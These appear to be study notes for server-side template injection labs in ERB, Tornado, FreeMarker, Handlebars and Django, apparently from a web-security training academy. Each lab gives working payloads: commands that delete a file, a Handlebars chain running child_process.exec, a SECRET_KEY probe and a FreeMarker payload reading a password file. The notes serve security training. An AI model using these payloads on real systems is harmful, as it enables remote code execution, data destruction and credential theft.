# SSTI
Similar as `XSS`, find somewhere where user's input is reflected.

## ERB Template - Ruby
| Template Syntax | URL Encoding |
| --- | --- |
| `%` | `%25` |
| `=` | `%3d` |
| `<%=` | `<%25%3d` |

## Lab 1: Using ERB template, delete file `morale.txt` from Carlos' home folder

```
<%= system("rm /home/carlos/morale.txt") %> 
```
Attack: Use `+` to join strings
```
<%25%3d+system("rm+/home/carlos/morale.txt")+%25> 
```


## Tornado Template - Python
## Lab 2: Using Tornado, delete file `morale.txt` from Carlos' home folder
Using `POST` call to update `blog-post-author-display` parameter:
```
blog-post-author-display=user.name}}{{7*7}}
```
Inject:
```
{% import os %}
{{ os.system('rm /home/carlos/morale.txt') }}
```
Attack:
```
blog-post-author-display=user.name}}{%+import+os+%}{{os.system('rm+/home/carlos/morale.txt')
```

## FreeMarker - Java
## Lab 3: Discover which template engine is and delete file `morale.txt` from Carlos' home folder
Attack:
```
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("rm /home/carlos/morale.txt") }
```
>[!WARNING]Outdated now

## Handlebars - NodeJS
## Lab 4: Discover which template engine is and delete file `morale.txt` from Carlos' home folder
Solution: Modify this exploit so that it calls require `"child_process").exec("rm /home/carlos/morale.txt")` as follows
```
wrtz{{#with "s" as |string|}}
    {{#with "e"}}
        {{#with split as |conslist|}}
            {{this.pop}}
            {{this.push (lookup string.sub "constructor")}}
            {{this.pop}}
            {{#with string.split as |codelist|}}
                {{this.pop}}
                {{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}
                {{this.pop}}
                {{#each conslist}}
                    {{#with (string.sub.apply 0 codelist)}}
                        {{this}}
                    {{/with}}
                {{/each}}
            {{/with}}
        {{/with}}
    {{/with}}
{{/with}}
```
Attack:
```
https://0ae400e803954a6a80c4da03003b00e9.web-security-academy.net/?message=foo%77%72%74%7a%7b%7b%23%77%69%74%68%20%22%73%22%20%61%73%20%7c%73%74%72%69%6e%67%7c%7d%7d%0a%20%20%20%20%7b%7b%23%77%69%74%68%20%22%65%22%7d%7d%0a%20%20%20%20%20%20%20%20%7b%7b%23%77%69%74%68%20%73%70%6c%69%74%20%61%73%20%7c%63%6f%6e%73%6c%69%73%74%7c%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%74%68%69%73%2e%70%6f%70%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%74%68%69%73%2e%70%75%73%68%20%28%6c%6f%6f%6b%75%70%20%73%74%72%69%6e%67%2e%73%75%62%20%22%63%6f%6e%73%74%72%75%63%74%6f%72%22%29%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%74%68%69%73%2e%70%6f%70%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%23%77%69%74%68%20%73%74%72%69%6e%67%2e%73%70%6c%69%74%20%61%73%20%7c%63%6f%64%65%6c%69%73%74%7c%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%74%68%69%73%2e%70%6f%70%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%74%68%69%73%2e%70%75%73%68%20%22%72%65%74%75%72%6e%20%72%65%71%75%69%72%65%28%27%63%68%69%6c%64%5f%70%72%6f%63%65%73%73%27%29%2e%65%78%65%63%28%27%72%6d%20%2f%68%6f%6d%65%2f%63%61%72%6c%6f%73%2f%6d%6f%72%61%6c%65%2e%74%78%74%27%29%3b%22%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%74%68%69%73%2e%70%6f%70%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%23%65%61%63%68%20%63%6f%6e%73%6c%69%73%74%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%23%77%69%74%68%20%28%73%74%72%69%6e%67%2e%73%75%62%2e%61%70%70%6c%79%20%30%20%63%6f%64%65%6c%69%73%74%29%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%74%68%69%73%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%2f%77%69%74%68%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%2f%65%61%63%68%7d%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%7b%7b%2f%77%69%74%68%7d%7d%0a%20%20%20%20%20%20%20%20%7b%7b%2f%77%69%74%68%7d%7d%0a%20%20%20%20%7b%7b%2f%77%69%74%68%7d%7d%0a%7b%7b%2f%77%69%74%68%7d%7d
```

## Django - Python
## Lab 5. Discover which template engine is and delete file `morale.txt` from Carlos' home folder
Step 1. Identify Server
```
{{ 7+7 }}
```
That gave an error in template, it printed the engine. Now it could be Jinja or Django DTE

Step 2. 
```
{% import os %}
```
Jinja would allow it, Django Templates are restricted.

Step 3. Identify Server
```
{{ 7|add:7 }}
```
It prints `14`, confirming is DTE.

Step 4. DTE has object such as `{{ request }}`, `{{ settings }}`. Try:
```
{{ request.SECRET_KEY }}
```

## FreeMarker - Java
## Lab 6. Discover which template engine is and read file `my_password.txt` from Carlos' home folder
Attack:
```
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```
Then convert to ASCII.